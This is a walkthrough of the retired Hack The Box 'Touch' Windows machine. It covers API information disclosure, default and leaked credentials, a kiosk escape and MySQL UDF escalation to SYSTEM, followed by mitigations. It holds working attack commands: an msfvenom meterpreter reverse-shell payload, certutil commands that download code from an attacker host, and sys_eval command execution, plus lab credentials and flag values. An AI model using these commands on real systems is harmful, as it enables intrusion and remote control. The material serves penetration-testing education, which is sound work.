---
layout: post
title: "Hack The Box: Touch Writeup"
date: 2026-10-21
categories: [Write-Ups, HTB]
tags: [hackthebox, windows, kiosk-escape, mysql-udf, privilege-escalation, information-disclosure, rdp]
description: "A beginner-friendly walkthrough of HTB's Touch machine (Season 12, Easy Windows):"
---

> **Note:** This writeup is published after the machine retired, in line with Hack The Box's policy of only permitting writeups for retired machines.

This writeup provides a detailed, beginner-friendly walkthrough of **Touch**, an Easy-rated Windows machine from **Hack The Box Season 12**. Despite the Easy rating, Touch delivers a surprisingly complete kill chain: an information-disclosure endpoint, a default credential, credentials sitting in plain sight, a locked-down check-in kiosk we have to escape, and finally a jump to `SYSTEM` by abusing a MySQL User-Defined Function.

Touch continues a storyline from the earlier **Layover** machine — we reuse a passenger name and booking reference discovered there. It's a nice reminder that real attackers rarely start from nothing; they carry context forward and look for where it still works.

### Challenge Overview

| Property | Value |
|----------|-------|
| **Platform** | Hack The Box |
| **Challenge Name** | Touch |
| **Difficulty** | Easy |
| **Operating System** | Windows |
| **Season** | Season 12 |
| **Number of Flags** | 2 (user & root) |
| **Target(s)** | 10.129.74.163 |
| **Completion Time** | ~2 hours |

![Challenge Overview](/images/WriteUps/HTB/Touch/overview.png)
*Figure 1: HTB Touch — machine information*

### What is a Kiosk Escape?

For readers new to this concept: a **kiosk** is a locked-down system designed to run a single application (think airport check-in terminals, ATMs, or museum info screens). The user is meant to interact only with that one app and nothing else — no desktop, no file explorer, no browser.

A **kiosk escape** is the act of breaking out of that restricted environment to reach the underlying operating system. These escapes rarely come from a single dramatic exploit. More often they come from an overlooked detail: a dialog the developer forgot to disable, a keyboard shortcut that spawns a new window, a help link that opens a full browser, or — as we'll see on Touch — an **error state** that hands the user something it shouldn't.

---

## Table of Contents

1. [Reconnaissance](#reconnaissance)
2. [Foothold: Information Disclosure to Portal Login](#foothold-information-disclosure-to-portal-login)
3. [User: RDP and the Kiosk Escape](#user-rdp-and-the-kiosk-escape)
4. [Privilege Escalation: MySQL UDF to SYSTEM](#privilege-escalation-mysql-udf-to-system)
5. [Captured Flags](#captured-flags)
6. [Vulnerabilities Exploited](#vulnerabilities-exploited)
7. [Defense / Mitigation](#defense--mitigation)
8. [Key Takeaways](#key-takeaways)

---

## Reconnaissance

### Initial Port Scan

We begin with a full TCP port scan to map the attack surface.

```bash
sudo nmap -sS -p- 10.129.74.163
```

```
PORT     STATE SERVICE
135/tcp  open  msrpc
3389/tcp open  ms-wbt-server
5985/tcp open  wsman
8443/tcp open  https-alt
```

This port profile is textbook Windows. Next we run a version and default-script scan on the open ports.

```bash
sudo nmap -sC -sV -p 135,3389,5985,8443 10.129.74.163
```

```
135/tcp  open  msrpc         Microsoft Windows RPC
3389/tcp open  ms-wbt-server Microsoft Terminal Service
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0
8443/tcp open  http          Microsoft HTTPAPI httpd 2.0
| http-cors: GET POST PUT OPTIONS
| http-title: Nexion DeviceHub - Login
|_http-server-header: Microsoft-HTTPAPI/2.0
```

**Command Breakdown:**
- `-sS` — SYN ("stealth") scan.
- `-p-` — scan all 65,535 TCP ports.
- `-sC` — run Nmap's default safe scripts.
- `-sV` — probe open ports to determine service/version info.

Key observations:

- **135 (msrpc)** — Windows RPC; useful for enumeration.
- **3389 (RDP)** and **5985 (WinRM)** — potential shell paths once we obtain credentials.
- **8443** — a web app titled *"Nexion DeviceHub - Login"*, served by `Microsoft-HTTPAPI`. The CORS header allows `PUT`, hinting at a backend REST API.

> **Tip:** Despite port 8443 and the `https-alt` label, the service actually speaks **plain HTTP**. `curl -k https://...` returns nothing until you switch to `http://`. Always verify the real protocol rather than trusting the port number.

### Enumerating the DeviceHub Portal

Browsing to `http://10.129.74.163:8443/login` shows a login form asking for a **device password**. Reading the page source reveals two useful breadcrumbs:

- A *"Forgot your password?"* hint stating that **the default password is the device serial number**.
- A hidden **"Scan Staff Badge"** feature that calls `POST /login/badge`.

The app is backed by an API. A quick probe of `/api` shows it is protected:

```bash
curl -s -i http://10.129.74.163:8443/api
```

```json
{"error":"Authentication required"}
```

Fuzzing the API surface uncovers an **unauthenticated** status endpoint:

```bash
ffuf -u http://10.129.74.163:8443/api/FUZZ \
  -w /usr/share/wordlists/seclists/Discovery/Web-Content/common.txt \
  -mc all -fc 404 -fs 0
```

```
status                  [Status: 200]
scan                    [Status: 405]
```

---

## Foothold: Information Disclosure to Portal Login

### The Status Endpoint Leaks the Serial

The `/api/status` endpoint is readable without authentication and leaks the device serial number:

```bash
curl -s http://10.129.74.163:8443/api/status
```

```json
{"device":"Nexion DeviceHub DH-100","serial":"NX-DH-2024-B7042",
 "firmware":"1.4.2","status":"online","uptime":69651}
```

Combined with the login hint (*default password = serial number*), the serial `NX-DH-2024-B7042` becomes the device password. Logging in with it succeeds and sets a session cookie:

```
nxsession = 84dd0c89c7594041a0587410e8f71def
```

![Portal login](/images/WriteUps/HTB/Touch/portal-login.png)
*Figure 2: The Nexion DeviceHub login portal*

### Credentials in the API Response

With the session cookie, more API routes open up. The authenticated `/api/printer` endpoint over-shares — it returns device credentials in plaintext:

```bash
curl -s http://10.129.74.163:8443/api/printer \
  -b 'nxsession=84dd0c89c7594041a0587410e8f71def'
```

```json
{"id":"prt-b7-042","name":"Boarding Pass Printer","model":"Nexion TP-820",
 ... ,"deviceUser":"KioskUser","devicePass":"K!0sk2026#"}
```

These look like operating-system credentials — and with RDP (3389) open, that's our route onto the host.

![DeviceHub dashboard exposing device credentials](/images/WriteUps/HTB/Touch/dashboard.png)
*Figure 3: The authenticated DeviceHub dashboard — the scanner and printer panels expose device usernames and passwords behind "show" toggles*

> **🧠 Think First!** Before reading on: you now have `KioskUser` / `K!0sk2026#` and both WinRM (5985) and RDP (3389) are open. Which service do you try first, and why might one fail where the other succeeds?

---

## User: RDP and the Kiosk Escape

### Validating the Credentials

Checking the credentials with `netexec` tells us the host is a standalone (workgroup) machine named `KIOSK-042`:

```bash
netexec winrm 10.129.74.163 -u 'KioskUser' -p 'K!0sk2026#'
```

```
WINRM  10.129.74.163  5985  KIOSK-042  [*] Windows 11 / Server 2025 (name:KIOSK-042) (domain:KIOSK-042)
WINRM  10.129.74.163  5985  KIOSK-042  [-] KIOSK-042\KioskUser:K!0sk2026#
```

WinRM rejects the account — `KioskUser` isn't a member of the *Remote Management Users* group — but RDP works:

```bash
xfreerdp /v:10.129.74.163 /u:KioskUser /p:'K!0sk2026#' /cert:ignore +clipboard /dynamic-resolution
```

**Command Breakdown:**
- `/cert:ignore` — accept the self-signed RDP certificate.
- `+clipboard` — share the clipboard both ways (very handy for copying the flag out).
- `/dynamic-resolution` — allow the window to resize cleanly.

### A Locked-Down Kiosk

RDP drops us not into a normal desktop but into a fullscreen **HTB Airways check-in kiosk**. The scanner-based flows (passport scan, staff badge) cannot be completed remotely — there is no physical scanner attached — so the intended move is to **escape** the kiosk, not satisfy it.

![Kiosk](/images/WriteUps/HTB/Touch/kiosk.png)
*Figure 4: The HTB Airways check-in kiosk running fullscreen*

The kiosk is a fullscreen browser. The escape does not come from a keyboard shortcut or a hidden menu — it comes from **forcing the application into an error state and following a link that the error hands back**.

Triggering the scanner into an error state (for example, by powering the scanner off) causes the kiosk to surface a link it shouldn't trust. Following that link **opens Microsoft Edge outside the kiosk sandbox** — a full browser running on the host.

### From Browser to Shell

From Edge we can browse the filesystem with `file:///C:/` and navigate to the user's desktop. The user flag is waiting there:

```
C:\Users\KioskUser\Desktop\user.txt
```

**🚩 User Flag Captured!**

```
d769501ed90a502271aabcc5ed85959b
```

From the browser we then stage a payload (hosted over a simple Python HTTP server), download it, and execute it to obtain a stable interactive session on the host as `KIOSK-042\KioskUser`.

```bash
# attacker box
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<attacker-ip> LPORT=4444 -f exe -o shell.exe
python3 -m http.server 8000
```

```powershell
# target (via the escaped browser / download)
certutil -urlcache -f http://<attacker-ip>:8000/shell.exe C:\Users\KioskUser\shell.exe
```

---

## Privilege Escalation: MySQL UDF to SYSTEM

### Host Enumeration

The `KioskUser` account lacks `SeImpersonatePrivilege`, so potato-style token-impersonation shortcuts are off the table — a strong hint that the intended path lies elsewhere. Exploring the filesystem, we find a MySQL installation at `C:\MySQL` and, crucially, a world-readable application directory:

```
C:\ProgramData\HTB Airways\
  db-config.ini          (access denied)
  db-sync-replica.ps1
  refresh-dates.bat
  refresh-dates.sql
```

### Plaintext Credentials in a Maintenance Script

While `db-config.ini` is access-denied, the maintenance batch script `refresh-dates.bat` is readable by any user and contains the MySQL **root** password in plaintext:

```bat
@echo off
C:\MySQL\bin\mysql.exe -u root -pHTB@irw4ys_DB!2026 < "C:\ProgramData\HTB Airways\refresh-dates.sql" 2>nul
```

### Confirming the UDF Prerequisites

Logging in as `root` and checking the environment:

```bash
C:\MySQL\bin\mysql.exe -u root -pHTB@irw4ys_DB!2026 -e "SELECT @@plugin_dir, @@version_compile_os, version();"
```

```
@@plugin_dir            @@version_compile_os    version()
C:\MySQL\lib\plugin\    Win64                   8.0.42
```

On Windows, the MySQL service typically runs as `LocalSystem`. As `root` we have `FILE` privilege and a writable plugin directory — everything needed to load a **User-Defined Function (UDF)** that executes operating-system commands as the service account, i.e. `SYSTEM`.

### Deploying the UDF

We fetch the 64-bit `lib_mysqludf_sys` DLL (shipped with Metasploit) and place it in the plugin directory:

```bash
# attacker box
cp /usr/share/metasploit-framework/data/exploits/mysql/lib_mysqludf_sys_64.dll /tmp/
python3 -m http.server 8000
```

```powershell
# target
certutil -urlcache -f http://<attacker-ip>:8000/lib_mysqludf_sys_64.dll C:\MySQL\lib\plugin\lib_mysqludf_sys_64.dll
```

> **Important:** The `SONAME` in `CREATE FUNCTION` must match the DLL's **exact filename** in the plugin directory, or MySQL throws `ERROR 1126 ... The specified module could not be found.`

Create the functions:

```sql
CREATE FUNCTION sys_exec RETURNS INT    SONAME 'lib_mysqludf_sys_64.dll';
CREATE FUNCTION sys_eval RETURNS STRING SONAME 'lib_mysqludf_sys_64.dll';
```

### Gaining SYSTEM

`sys_exec` runs commands but returns no output, and files it writes are owned by `SYSTEM` — so our low-privileged user can't read them back. `sys_eval` solves this by returning command output **directly in the query result**:

```bash
C:\MySQL\bin\mysql.exe -u root -pHTB@irw4ys_DB!2026 -e "SELECT sys_eval('whoami');"
```

```
nt authority\system
```

And finally, the root flag:

```bash
C:\MySQL\bin\mysql.exe -u root -pHTB@irw4ys_DB!2026 -e "SELECT sys_eval('type C:\\Users\\Administrator\\Desktop\\root.txt');"
```

**🚩 Root Flag Captured!**

```
df1d2847cd031f171322fd90cee8c8cf
```

---

## Captured Flags

| Flag | Location | Value |
|------|----------|-------|
| **User** | `C:\Users\KioskUser\Desktop\user.txt` | `d769501ed90a502271aabcc5ed85959b` |
| **Root** | `C:\Users\Administrator\Desktop\root.txt` | `df1d2847cd031f171322fd90cee8c8cf` |

---

## Vulnerabilities Exploited

1. **Information Disclosure (Unauthenticated API)** — `/api/status` exposes the device serial number without authentication.
2. **Default Credentials** — the device password is simply the serial number, as documented in the portal's own help text.
3. **Sensitive Data Exposure** — the authenticated `/api/printer` endpoint returns OS credentials (`KioskUser` / `K!0sk2026#`) in plaintext.
4. **Insufficient Kiosk Hardening** — an error state in the kiosk application opens a full browser outside the sandbox, allowing filesystem access and code execution.
5. **Plaintext Credentials in a World-Readable File** — a maintenance script holds the MySQL `root` password, readable by any authenticated user.
6. **MySQL UDF Abuse** — a database service running as `SYSTEM` is leveraged via a user-defined function to execute OS commands with full privileges.

---

## Defense / Mitigation

- **Lock down status/diagnostic endpoints.** Device identifiers like serial numbers should not be returned to unauthenticated clients.
- **Never use derivable defaults.** A password equal to a value anyone can read (the serial) is equivalent to no password at all. Force a password change on first use.
- **Do not return secrets in API responses.** Operating-system or device credentials should never appear in a JSON payload.
- **Harden kiosks thoroughly.** Disable error links, new-window shortcuts, file dialogs, and any route out of the single intended application. Test the *failure* paths, not just the happy path.
- **Treat scripts and source as sensitive.** Maintenance scripts, config files, and deployment artifacts should not store plaintext credentials and should not be world-readable.
- **Run services with least privilege.** A database engine rarely needs to run as `LocalSystem`; a constrained service account would blunt the UDF escalation.

---

## Key Takeaways

Touch is the kind of box that makes you a better analyst rather than making you feel like a wizard. Its lessons mirror real engagements almost exactly:

- **Read what the system is already telling you.** The serial, the credentials in the API response, and the readable maintenance script were all sitting in plain sight.
- **Default credentials are a liability waiting for a reason.** The portal documented its own default password in its help text.
- **Error messages are an attack surface.** The entire kiosk escape came from forcing a failure and noticing what the error path handed back.
- **Privilege escalation is often just credential discovery.** Reaching `SYSTEM` needed no memory-corruption exploit — only a password left in a file anyone could read, plus a well-known database technique.

### Ethical Considerations

As you develop these skills, it is crucial to maintain strong ethical standards. Only test systems you own or for which you have explicit written permission to assess. When you discover vulnerabilities in production systems, report them responsibly to the affected organizations following coordinated-disclosure guidelines. Use your skills to make computing infrastructure safer for everyone, not to cause harm.

---

**Disclaimer**: This writeup is intended for educational purposes only. All techniques demonstrated should only be used in authorized testing environments such as CTF challenges, personal labs, or with explicit permission from system owners. Unauthorized access to computer systems is illegal.

---

*Thanks for reading! If you found this writeup helpful, consider sharing it with others learning penetration testing. Feel free to connect with me for discussions about cybersecurity, CTF challenges, or questions about this writeup.*

**Happy Hacking (Ethically)! 🔐🎯**

---
